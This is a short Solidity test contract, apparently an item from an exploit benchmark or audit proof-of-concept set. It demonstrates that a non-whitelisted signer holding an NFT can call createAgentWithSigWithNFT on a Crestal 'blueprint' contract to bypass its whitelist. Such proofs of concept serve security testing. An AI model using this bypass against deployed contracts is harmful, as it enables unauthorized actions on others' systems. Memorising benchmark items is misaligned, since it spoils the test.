// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    uint256 constant PK = 0xA11CE;
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "base64Proposal";
    string constant URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);

        address signer = vm.addr(PK);
        nft = new MockERC721();
        nft.mint(signer, TOKEN_ID);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithSigWithNFT,
            (PID, PROPOSAL, address(0), URL, sig, TOKEN_ID)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint256(blueprint.nftTokenIdMap(TOKEN_ID)), 2, "agent not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "no deployment request");
    }
}
